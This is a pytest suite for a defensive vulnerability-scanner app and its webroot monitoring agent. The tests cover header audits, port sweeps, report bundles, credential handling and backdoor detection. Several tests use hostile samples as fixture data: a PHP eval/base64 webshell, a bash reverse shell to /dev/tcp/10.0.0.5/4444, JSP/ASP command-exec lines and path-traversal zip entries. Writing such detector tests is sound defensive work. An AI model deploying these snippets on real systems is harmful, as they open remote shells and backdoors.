"""Desktop app tests: optional licensing, offline audits."""
import json
import sys
import threading
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "desktop"))
import shield_va_desktop as desk  # noqa: E402


def test_advanced_header_policy_checks():
    findings = desk.audit_header_policy("example.test", {
        "permissions-policy": "camera=*, geolocation=*",
        "cross-origin-opener-policy": "unsafe-none",
        "cross-origin-resource-policy": "cross-origin",
    })
    titles = {f["title"] for f in findings}
    assert "Permissions-Policy allows sensitive features broadly" in titles
    assert "Cross-Origin-Opener-Policy is permissive" in titles
    assert "Cross-Origin-Resource-Policy allows cross-origin reads" in titles
    assert "X-Permitted-Cross-Domain-Policies missing" in titles


def test_exhaustive_profile_sweeps_every_tcp_port():
    ports = desk.build_port_inventory("exhaustive")
    assert len(ports) == 65535
    assert ports[0][0] == 1 and ports[-1][0] == 65535
    known = dict(ports)
    assert known[443] == "HTTPS"
    assert known[65123] == "unknown"
    assert len(desk.build_port_inventory("basic")) == len(desk.COMMON_PORTS)
    assert desk.build_port_inventory("basic", 12345)[-1] == (12345, "Target-Port")


def test_report_shows_scan_coverage():
    report = {
        "target": "example.test", "mode": "exhaustive", "scanned_at": "2026-12-14T00:00:00Z",
        "findings": [],
        "coverage": {"ports_probed": 65535, "open_ports": 2, "active_requests": 140,
                     "pages_crawled": 20, "elapsed_seconds": 61.2},
    }
    page = desk.render_html_report(report)
    assert "Ports probed:" in page and "65,535" in page
    assert "Open ports:" in page and "Web requests:" in page and "Duration:" in page


def test_report_shows_coverage_ledger_headline():
    report = {
        "target": "example.test", "mode": "was", "scanned_at": "2026-12-14T00:00:00Z",
        "findings": [],
        "coverage": {"ports_probed": 1000, "pages_crawled": 4},
        "active_scan": {"parameters_discovered": 5, "parameters_tested": 2,
                        "forms_discovered": 1, "discovery": {"wordlist_entries": 10, "paths_tested": 4},
                        "limitations": []},
    }
    page = desk.render_html_report(report)
    assert "Coverage ledger" in page
    assert "assets tested" in page
    assert "HTTP parameters" in page


def test_report_bundle_has_every_format_evidence_and_manifest(tmp_path):
    report = {
        "target": "example.test", "mode": "basic", "scanned_at": "2026-12-14T00:00:00Z",
        "findings": [{"check_id": "HDR-001", "title": "Missing HSTS", "severity": "medium",
                      "evidence": {"header": "strict-transport-security"}}],
        "coverage": {"ports_probed": 20, "pages_crawled": 1},
    }
    path = desk.save_report_bundle(report, tmp_path / "bundle.zip")
    assert path.suffix == ".zip" and path.stat().st_size > 0
    with zipfile.ZipFile(path) as archive:
        names = set(archive.namelist())
        assert {"report.html", "report.pdf", "report.json", "report.csv",
                "coverage.md", "evidence.json", "manifest.json"} <= names
        manifest = json.loads(archive.read("manifest.json"))
        assert manifest["target"] == "example.test"
        assert manifest["files"]["report.pdf"]["sha256"]
        assert manifest["integrity"]
        pdf = archive.read("report.pdf")
        assert pdf.startswith(b"%PDF-1.4")
        evidence = json.loads(archive.read("evidence.json"))
        assert evidence[0]["check_id"] == "HDR-001"


def test_licensing_has_no_hardcoded_secrets_and_is_opt_in():
    src = (Path(desk.__file__)).read_text(encoding="utf-8").lower()
    for word in ("csva-", "license_key", "signing_key", "private_key", "license_secret"):
        assert word not in src
    # Paid enforcement is a deployment switch, off by default.
    assert "cs_require_license" in src
    assert desk.LICENSE_REQUIRED is False


def test_preferences_round_trip_and_corrupt_file(tmp_path):
    path = tmp_path / "preferences.json"
    defaults = desk.load_preferences(path)
    assert defaults["theme"] in ("light", "dark")
    assert isinstance(defaults["confirm_exit"], bool)
    desk.save_preferences({"theme": "dark", "server_url": "https://shield.example",
                           "confirm_exit": False}, path)
    stored = desk.load_preferences(path)
    assert stored == {"theme": "dark", "server_url": "https://shield.example", "confirm_exit": False}
    path.write_text("{not json", encoding="utf-8")
    assert desk.load_preferences(path)["theme"] in ("light", "dark")


def test_preferences_ignore_unknown_or_invalid_values(tmp_path):
    path = tmp_path / "preferences.json"
    path.write_text('{"theme": "neon", "server_url": "  ", "confirm_exit": "yes", "evil": 1}',
                    encoding="utf-8")
    stored = desk.load_preferences(path)
    assert stored["theme"] in ("light", "dark")
    assert stored["server_url"] == desk.DEFAULT_SERVER_URL
    assert stored["confirm_exit"] is True
    assert "evil" not in stored


def test_zip_audit_and_reports(tmp_path):
    zpath = tmp_path / "src.zip"
    with zipfile.ZipFile(zpath, "w") as zf:
        zf.writestr("app.py", 'API_KEY = "supersecretvalue123"\nos.system("ls")\n')
        zf.writestr(".env", "DB_PASS=1234\n")
    rep = desk.scan_zip_or_folder(str(zpath))
    assert rep["files_scanned"] == 2 and len(rep["findings"]) >= 3
    assert "Vulnerability Assessment Report" in desk.render_html_report(rep)
    pdf = desk.render_pdf_report(rep)
    assert pdf.startswith(b"%PDF-1.4") and b"%%EOF" in pdf[-32:]
    for fmt, suffix in (("PDF", ".pdf"), ("HTML", ".html"), ("CSV", ".csv"), ("JSON", ".json")):
        saved = desk.save_report_file(rep, fmt, tmp_path / "new" / f"source-report{suffix}")
        assert saved.is_file() and saved.stat().st_size > 0
        if fmt == "PDF":
            assert saved.read_bytes().startswith(b"%PDF-1.4")
        else:
            assert "app.py" in saved.read_text(encoding="utf-8-sig")


@pytest.fixture()
def local_server():
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Access-Control-Allow-Origin", "*")
            self.end_headers()
            if self.path.startswith("/shell.php"):
                self.wfile.write(b"FilesMan WSO 2.5")
            else:
                self.wfile.write(b"ok")

        def log_message(self, *a):
            return

    srv = HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield srv.server_address[1]
    srv.shutdown()
    srv.server_close()


def test_basic_and_advanced_scans_work_without_any_key(local_server):
    port = local_server
    basic = desk.scan_host(f"http://127.0.0.1:{port}", advanced=False)
    assert "Content Security Policy missing" in [f["title"] for f in basic["findings"]]
    adv = desk.scan_host(f"http://127.0.0.1:{port}", advanced=True)
    assert any("Wildcard CORS" in f["title"] for f in adv["findings"])
    assert any(p["port"] == port for p in adv["open_ports"])
    assert {basic["mode"], adv["mode"]} == {"basic", "deep"}


def test_deep_scan_detects_remote_webshell_marker(local_server):
    report = desk.scan_host(f"http://127.0.0.1:{local_server}", profile="deep")
    titles = [finding["title"] for finding in report["findings"]]
    assert "Possible webshell exposed at /shell.php" in titles
    shell = next(f for f in report["findings"] if f["title"].startswith("Possible webshell"))
    assert shell["severity"] == "critical"


@pytest.fixture()
def reflecting_server():
    from urllib.parse import parse_qs, urlsplit

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            parsed = urlsplit(self.path)
            if parsed.path == "/":
                body = '<html><body><a href="/page?q=hello">page</a></body></html>'
            elif parsed.path == "/page":
                value = (parse_qs(parsed.query).get("q") or [""])[0]
                body = f"<html><body>You searched: {value}</body></html>"
            else:
                self.send_response(404)
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            raw = body.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, *a):
            return

    srv = HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield srv.server_address[1]
    srv.shutdown()
    srv.server_close()


def test_advanced_scan_runs_active_engine(reflecting_server):
    report = desk.scan_host(f"http://127.0.0.1:{reflecting_server}", advanced=True)
    titles = [finding["title"] for finding in report["findings"]]
    assert "Reflected input (possible XSS)" in titles
    assert report["active_scan"]["pages_crawled"] >= 2
    assert report["active_scan"]["parameters_tested"] >= 1


def test_scheduled_advanced_and_zip_scans_no_longer_need_a_license(local_server, tmp_path):
    rep = desk.execute_scheduled_scan({"id": "T1", "target": f"http://127.0.0.1:{local_server}", "scan_type": "advanced"}, save_report=False)
    assert rep["findings"]
    zpath = tmp_path / "a.zip"
    with zipfile.ZipFile(zpath, "w") as zf:
        zf.writestr("x.py", 'password = "hunter2hunter2"\n')
    assert desk.execute_scheduled_scan({"id": "T2", "target": str(zpath), "scan_type": "zip"}, save_report=False)["findings"]


def test_schedule_helpers():
    dt = desk.parse_schedule_datetime("2026-11-28", "14:30")
    assert (dt.year, dt.hour, dt.minute) == (2026, 14, 30)
    assert desk.compute_next_run(dt, "once") is None
    assert desk.compute_next_run(dt, "daily", now=dt).day == 29


def test_updater_refuses_plain_http_to_remote_hosts():
    desk.update_support.require_secure_url("https://scan.example.com")
    desk.update_support.require_secure_url("http://127.0.0.1:3000")
    with pytest.raises(ValueError):
        desk.update_support.require_secure_url("http://scan.example.com")


def test_zip_audit_flags_posix_windows_and_mixed_path_traversal(tmp_path):
    zpath = tmp_path / "unsafe.zip"
    with zipfile.ZipFile(zpath, "w") as zf:
        zf.writestr("../outside.py", "print('x')")
        zf.writestr("C:\\Windows\\Temp\\evil.py", "print('x')")
        zf.writestr("..\\..\\outside.py", "print('x')")
        zf.writestr("/etc/cron.d/evil.py", "print('x')")
    report = desk.scan_zip_or_folder(str(zpath))
    flagged = [f for f in report["findings"] if "Path Entry" in f["title"]]
    assert len(flagged) == 4


def test_folder_scan_does_not_follow_symlinks_outside_root(tmp_path):
    root = tmp_path / "source"
    root.mkdir()
    outside = tmp_path / "outside.py"
    outside.write_text('password = "outside-secret-value"')
    link = root / "linked.py"
    try:
        link.symlink_to(outside)
    except (OSError, NotImplementedError):
        pytest.skip("Symlinks are unavailable on this platform")
    report = desk.scan_zip_or_folder(str(root))
    assert report["files_scanned"] == 0
    assert not any("outside-secret" in str(f) for f in report["findings"])


sys.path.insert(0, str(Path(desk.__file__).resolve().parent / "agent"))
import cybersoft_shield_agent as agent  # noqa: E402


def test_webroot_agent_detects_webshell_upload_and_sensitive_metadata(tmp_path):
    root = tmp_path / "site"
    (root / "wp-content" / "uploads").mkdir(parents=True)
    (root / "wp-content" / "uploads" / "x.php").write_text("<?php eval(base64_decode($_POST['x']));")
    (root / ".git").mkdir()
    (root / ".env").write_text("SECRET=not-copied-to-report")
    report = agent.scan_root(str(root))
    titles = [finding["title"] for finding in report["findings"]]
    assert "Executable server-side script inside upload directory" in titles
    assert "PHP dynamic execution of encoded payload" in titles
    assert "Potential secret or private-key file in webroot" in titles
    assert "Version-control metadata directory in webroot" in titles
    assert "not-copied-to-report" not in str(report)


def test_webroot_agent_baseline_detects_changes_and_blocks_risky_baseline(tmp_path):
    root = tmp_path / "site"
    root.mkdir()
    (root / "index.html").write_text("hello")
    baseline_path = tmp_path / "state" / "site.json"
    created = agent.create_baseline(str(root), str(baseline_path))
    assert created["files_baselined"] == 1
    (root / "index.html").write_text("changed")
    (root / "new.txt").write_text("new")
    report = agent.scan_root(str(root))
    baseline = __import__("json").loads(baseline_path.read_text())
    delta = agent.compare_baseline(report, baseline)
    assert delta["modified_files"] == ["index.html"]
    assert delta["new_files"] == ["new.txt"]

    (root / ".env").write_text("SECRET=value")
    with pytest.raises(ValueError, match="critical/high"):
        agent.create_baseline(str(root), str(baseline_path))
    agent.create_baseline(str(root), str(baseline_path), force=True)


def test_webroot_agent_refuses_baseline_inside_webroot(tmp_path):
    root = tmp_path / "site"
    root.mkdir()
    with pytest.raises(ValueError, match="outside"):
        agent.create_baseline(str(root), str(root / "baseline.json"))


def test_webroot_agent_blocks_baseline_when_scan_coverage_is_incomplete(tmp_path):
    root = tmp_path / "site"
    root.mkdir()
    (root / "index.html").write_text("hello")
    outside = tmp_path / "outside.txt"
    outside.write_text("outside")
    try:
        (root / "linked.txt").symlink_to(outside)
    except (OSError, NotImplementedError):
        pytest.skip("Symlinks are unavailable on this platform")
    with pytest.raises(ValueError, match="coverage gap"):
        agent.create_baseline(str(root), str(tmp_path / "baseline.json"))


def test_webroot_guard_desktop_module_uses_local_agent_only(tmp_path):
    sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "desktop"))
    import shield_guard_desktop as guard
    root = tmp_path / "webroot"
    root.mkdir()
    (root / "index.html").write_text("safe static content", encoding="utf-8")
    baseline_path = tmp_path / "state" / "baseline.json"
    created = guard.create_baseline(str(root), str(baseline_path))
    assert created["files_baselined"] == 1
    (root / "index.html").write_text("changed", encoding="utf-8")
    report = guard.scan_root(str(root))
    baseline = __import__("json").loads(baseline_path.read_text(encoding="utf-8"))
    delta = guard.compare_baseline(report, baseline)
    assert delta["modified_files"] == ["index.html"]
    assert guard.APP_VERSION == "1.2.0"



def test_zip_source_scan_profiles_have_increasing_coverage(tmp_path):
    zpath = tmp_path / "profiles.zip"
    with zipfile.ZipFile(zpath, "w") as zf:
        zf.writestr("app.py", 'password = "secret-password-value"\nsubprocess.run(["echo", "ok"], shell=True)\nDEBUG = True\nimport random\ntoken = random.random()\n')
    basic = desk.scan_zip_or_folder(str(zpath), profile="basic")
    advanced = desk.scan_zip_or_folder(str(zpath), profile="advanced")
    deep = desk.scan_zip_or_folder(str(zpath), profile="deep")
    assert basic["profile"] == "basic"
    assert advanced["profile"] == "advanced"
    assert deep["profile"] == "deep"
    assert len(basic["findings"]) <= len(advanced["findings"]) <= len(deep["findings"])
    with pytest.raises(ValueError):
        desk.scan_zip_or_folder(str(zpath), profile="invalid")


def test_branded_report_variants_and_current_desktop_version():
    report = {
        "target": "example.test", "mode": "basic", "scanned_at": "2026-12-10T00:00:00Z",
        "findings": [{"severity": "high", "title": "Missing security header",
                      "evidence": {"header": "Content-Security-Policy"},
                      "recommendation": "Configure a restrictive policy."}],
    }
    scan_only = desk.render_html_report(report, "scan_only")
    full = desk.render_html_report(report, "with_recommendations")
    no_recommendation = desk.render_html_report(report, "without_recommendations")
    assert "CYBERSOFT SHIELD" in full or "CyberSoft Shield" in full
    assert "recommendation" not in scan_only.lower()
    assert "Configure a restrictive policy" in full
    assert "Configure a restrictive policy" not in no_recommendation
    assert desk.APP_VERSION == "4.12.3"
    assert b"CRITICAL" in desk.render_pdf_report(report, "scan_only")



def test_branded_pdf_report_paginates_without_dropping_tail_findings():
    import re
    import importlib.util
    from pathlib import Path
    source = Path(__file__).resolve().parents[2] / "desktop" / "shield_va_desktop.py"
    spec = importlib.util.spec_from_file_location("desktop_pdf_pagination_test", source)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    findings = [{
        "severity": "medium",
        "title": f"Pagination test finding {i:02d}",
        "evidence": {"path": f"/sample/file-{i}.py", "line": i, "detail": "evidence " * 12},
        "recommendation": "Apply the remediation and verify the change. " * 4,
    } for i in range(1, 46)]
    pdf = module.render_pdf_report({
        "target": "pagination.test", "mode": "deep", "scanned_at": "2026-12-10",
        "findings": findings,
    }, "with_recommendations")
    pages = len(re.findall(rb"/Type /Page\b", pdf))
    assert pages >= 2
    assert b"Pagination test finding 45" in pdf


def test_scan_profiles_are_basic_standard_and_deep_with_legacy_aliases():
    assert desk.SCAN_PROFILES == ("basic", "standard", "deep")
    assert desk.normalize_scan_profile("basic") == "basic"
    assert desk.normalize_scan_profile("standard") == "standard"
    assert desk.normalize_scan_profile("deep") == "deep"
    assert desk.normalize_scan_profile("advanced") == "deep"
    assert desk.normalize_scan_profile("was") == "deep"
    assert desk.normalize_scan_profile(advanced=True) == "deep"


def test_credentials_build_headers_and_never_leak_secrets():
    basic = desk.build_auth_headers({"type": "basic", "username": "alice", "password": "s3cret"})
    assert basic["Authorization"].startswith("Basic ")
    assert desk.build_auth_headers({"type": "bearer", "token": "tok-123"}) == {"Authorization": "Bearer tok-123"}
    assert desk.build_auth_headers({"type": "cookie", "cookie": "a=1; b=2"}) == {"Cookie": "a=1; b=2"}
    assert desk.build_auth_headers({"type": "none"}) == {}

    calls = []

    def fake_probe(*args, **kwargs):
        calls.append((args, kwargs))
        return {"set_cookies": ["session=abc; Path=/; HttpOnly"], "body": "Welcome back", "status_code": 200}

    headers, summary = desk.resolve_auth_headers(
        {"type": "form", "login_url": "https://example.test/login", "username": "alice",
         "password": "s3cret", "success_text": "Welcome back"},
        "example.test", "127.0.0.1", 443, True, probe=fake_probe)
    assert headers == {"Cookie": "session=abc"}
    assert summary == {"mode": "form", "applied": True, "cookies": 1}
    assert calls and calls[0][1]["method"] == "POST"
    assert "s3cret" not in json.dumps(summary)


def test_base64_credentials_are_applied_but_not_stored(local_server):
    report = desk.scan_host(f"http://127.0.0.1:{local_server}", profile="basic",
                            credentials={"type": "basic", "username": "alice", "password": "s3cret"})
    assert report["authentication"] == {"mode": "basic", "applied": True}
    dumped = json.dumps(report)
    assert "s3cret" not in dumped and "YWxpY2U" not in dumped


def test_scan_history_profiles_and_project_round_trip(tmp_path):
    report = {"target": "example.test", "mode": "deep", "risk_score": 42,
              "findings": [{"severity": "high", "title": "Missing HSTS"}]}
    summary = desk.save_scan_profile(report, directory=tmp_path)
    assert summary["target"] == "example.test" and summary["findings"] == 1
    rows = desk.list_scan_profiles(tmp_path)
    assert [row["id"] for row in rows] == [summary["id"]]
    entry = desk.load_scan_profile(summary["id"], tmp_path)
    assert entry["report"]["risk_score"] == 42

    project = desk.save_scan_project([entry], tmp_path / "project.cssproj")
    loaded = desk.load_scan_project(project)
    assert loaded[0]["report"]["target"] == "example.test"
    imported_dir = tmp_path / "imported"
    assert desk.import_scan_profiles(loaded, imported_dir) == 1
    assert len(desk.list_scan_profiles(imported_dir)) == 1

    assert desk.delete_scan_profile(summary["id"], tmp_path) is True
    assert desk.list_scan_profiles(tmp_path) == []
    desk.save_scan_profile(report, directory=tmp_path)
    assert desk.clear_scan_history(tmp_path) == 1


def test_webroot_agent_detects_jsp_asp_and_backdoor_indicators():
    from agent import cybersoft_shield_agent as agent
    text = "\n".join([
        'Runtime.getRuntime().exec(request.getParameter("cmd"));',
        'eval request("cmd")',
        "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1",
        "powershell -enc " + "A" * 60,
    ])
    titles = {title for _sev, title, pattern, _rec in agent.RULES if pattern.search(text)}
    assert any("JSP" in title for title in titles)
    assert any("ASP" in title for title in titles)
    assert any("Reverse-shell" in title for title in titles)
    assert any("PowerShell" in title for title in titles)
